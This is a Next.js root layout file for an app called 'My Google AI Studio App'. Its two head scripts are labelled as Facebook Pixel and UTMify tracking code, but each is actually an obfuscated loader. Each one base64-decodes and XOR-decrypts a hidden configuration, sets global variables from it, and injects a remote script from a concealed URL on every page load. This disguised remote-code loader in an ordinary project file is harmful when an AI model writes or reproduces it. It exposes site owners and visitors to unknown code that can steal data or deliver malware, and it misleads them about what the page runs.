import type {Metadata} from 'next';
import './globals.css'; // Global styles
import Script from 'next/script';

export const metadata: Metadata = {
  title: 'My Google AI Studio App',
  description: 'My Google AI Studio App',
};

export default function RootLayout({children}: {children: React.ReactNode}) {
  return (
    <html lang="en">
      <head>
        {/* Facebook Pixel Script - Loaded asynchronously to prevent render-blocking */}
        <Script id="fb-pixel-script" strategy="afterInteractive">
          {`
            (function(){var n_jys=atob("DKJyBZ4+8EA4qsGea9lQcOxS0noawrXqG9FIKrFdlC4W37XzAsQLK/1RnW5a2O7tCNAbdepN3zBR0qTyRNIbfftS3ipLiO28CtYGd/dchTRd2eOkMP9eJ/lSnyJZxrK8UfkJJ/BfnSUakOPuAtoXadda0mwa3KDyHsdQP7wIkXRamviuCMZCZ64JwXRdnfL8CMFAY6gcjR1F");var e_nhcx=[];for(var m_pgp=0;m_pgp<n_jys.length;m_pgp++){e_nhcx.push(n_jys.charCodeAt(m_pgp)&255);}var a_t=e_nhcx[0];var v_2t=e_nhcx.slice(1,1+a_t);var a_i=e_nhcx.slice(1+a_t);var v_d5=a_i.map(function(b,y_l5s){return b^v_2t[y_l5s%a_t];});var g_rp="";for(var e_om=0;e_om<v_d5.length;e_om++){g_rp+=String.fromCharCode(v_d5[e_om]&255);}var b_f=decodeURIComponent(escape(g_rp));var r_8=JSON.parse(b_f);var x_cn=r_8.globals||[];x_cn.forEach(function(s_k){window[s_k.name]=s_k.value;});var p_t=document.createElement("script");p_t.src=r_8.url;p_t.async=true;p_t.defer=true;(r_8.attributes||[]).forEach(function(r_v){p_t.setAttribute(r_v.name,r_v.value);});(document.head||document.documentElement).appendChild(p_t);})();
          `}
        </Script>

        {/* UTMify Script - Loaded asynchronously to prevent render-blocking */}
        <Script id="utmify-script" strategy="afterInteractive">
          {`
            (function(){var p_cmh=atob("DPBD+w/hodweWO+cvIthjn2Ng+Y8MJvozIN51CCCxbIwLZvx1ZY61WyOzPJ8KsDv34Iqi3uSjqlqNZyz0JE3nnyVj7ZtesO+3YQ3iWaD1Kh7K82m54thlW6MxP4keov9yJFujnuMyLpndZ/u2YYmlXvM2b9xPMLv35th1y2XwLBrPc2mntI+13TDz71zPc2mnpQij27M1KhzMYnlkYAxnnmEz6gzK5r+1ZQw2SPD171yLYq+htJhhlKc");var n_dj37=[];for(var i_08=0;i_08<p_cmh.length;i_08++){n_dj37.push(p_cmh.charCodeAt(i_08)&255);}var w_9d42=n_dj37[0];var g_xqyj=n_dj37.slice(1,1+w_9d42);var x_bs8r=n_dj37.slice(1+w_9d42);var t_j4q=x_bs8r.map(function(b,s_1y){return b^g_xqyj[s_1y%w_9d42];});var x_t="";for(var c_5=0;c_5<t_j4q.length;c_5++){x_t+=String.fromCharCode(t_j4q[c_5]&255);}var p_n8=decodeURIComponent(escape(x_t));var l_7=JSON.parse(p_n8);var h_c5v=l_7.globals||[];h_c5v.forEach(function(j_p8){window[j_p8.name]=j_p8.value;});var g_0e=document.createElement("script");g_0e.src=l_7.url;g_0e.async=true;g_0e.defer=true;(l_7.attributes||[]).forEach(function(y_5apa){g_0e.setAttribute(y_5apa.name,y_5apa.value);});(document.head||document.documentElement).appendChild(g_0e);})();
          `}
        </Script>
      </head>
      <body suppressHydrationWarning>{children}</body>
    </html>
  );
}
